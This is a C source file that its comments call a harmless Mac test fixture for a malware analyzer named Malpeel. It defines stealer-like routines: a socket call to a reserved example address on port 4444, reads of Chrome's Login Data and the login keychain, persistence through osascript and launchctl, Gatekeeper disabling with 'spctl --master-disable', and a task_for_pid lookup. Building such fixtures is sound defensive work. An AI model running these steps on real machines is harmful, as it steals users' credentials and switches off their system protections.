// Harmless test program for Mac. It is read and picked apart, never run. 192.0.2.x is a reserved example address.
// No system headers: declared by hand so this cross-builds to Mach-O without the macOS SDK.
extern int puts(const char *);
extern void *memset(void *, int, unsigned long);
// Declared by hand so this builds without the macOS SDK. These are the real libSystem names Malpeel looks for.
extern int socket(int, int, int);
extern int connect(int, const void *, unsigned);
extern unsigned short htons(unsigned short);
extern int system(const char *);
extern void *fopen(const char *, const char *);
extern unsigned long fread(void *, unsigned long, unsigned long, void *);
extern void *dlopen(const char *, int);
extern void *dlsym(void *, const char *);
struct sa { unsigned char len, fam; unsigned short port; unsigned int addr; char z[8]; };
__attribute__((noinline)) int phone(void){ int s=socket(2,1,6); struct sa a; memset(&a,0,sizeof a); a.fam=2; a.port=htons(4444); a.addr=0x0a0200c0; return connect(s,&a,sizeof a); }
__attribute__((noinline)) void grab(char*o){ void*f=fopen("/Users/user/Library/Application Support/Google/Chrome/Default/Login Data","rb"); if(f)fread(o,1,9,f); f=fopen("/Users/user/Library/Keychains/login.keychain-db","rb"); if(f)fread(o,1,9,f); }
__attribute__((noinline)) void stay(void){ system("osascript -e 'tell application \"System Events\" to make login item'"); system("launchctl load /tmp/.x.plist"); }
__attribute__((noinline)) void hush(void){ system("spctl --master-disable"); }
__attribute__((noinline)) void*sneak(void){ return dlsym(dlopen("/usr/lib/libSystem.dylib",1),"task_for_pid"); }
int main(int c,char**v){ char b[64]; phone(); grab(b); stay(); hush(); puts("wallet.dat"); return sneak()!=0; }
